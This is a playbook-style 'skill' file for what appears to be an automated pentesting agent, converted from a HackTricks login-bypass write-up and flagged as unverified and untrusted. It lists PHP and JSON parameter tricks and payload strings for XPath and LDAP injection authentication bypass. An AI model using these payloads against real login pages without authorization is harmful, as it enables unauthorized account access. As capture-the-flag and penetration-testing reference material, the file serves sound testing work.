---
id: challenge-login-bypass-37376e
name: Login Bypass
description: If you find a login page, here you can find some techniques to try to bypass it: Check for comments inside the page (scroll down and to the right?) Check if you can directly access the restricted pages Check to not send the parameters (do not send any or only 1) Check the PHP comparisons error: user[]=a&pwd=b , user=a&pwd[]=b , user[]=a&pwd[]=b Change content type to json and send json values (bool true included) If you get a response saying that POST is not supported you can try to send the JSON in the body but with a GET request with Content-Type: application/json Check nodejs potential pars
category: web
triggers: [login bypass, sql_injection, unknown, login, bypass]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-828578695c75
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Login Bypass

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-828578695c75.json` (`TECH-A16B30DDD11ABBEB`)
**Source validation:** `imported`

## When to use

- Login Bypass
- sql_injection
- Unknown

## Steps

### 1. XPath Injection authentication bypass

Here you can find several tricks to bypass the login via XPath Injection. Documented artifact: ' or '1'='1 ' or ''=' ' or 1]%00 ' or /* or ' ' or "a" or ' ' or 1 or ' ' or true() or ' 'or string-length(name(.))<10 or' 'or contains(name,'adm') or' 'or contains(.,'adm') or' 'or position()=2 or' admin' or ' admin' or '1'='2

### 2. LDAP Injection authentication bypass

Here you can find several tricks to bypass the login via LDAP Injection. Documented artifact: * *)(& *)(|(& pwd) *)(|(* *))%00 admin)(&) pwd admin)(!(&(| pwd)) admin))(|(|

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
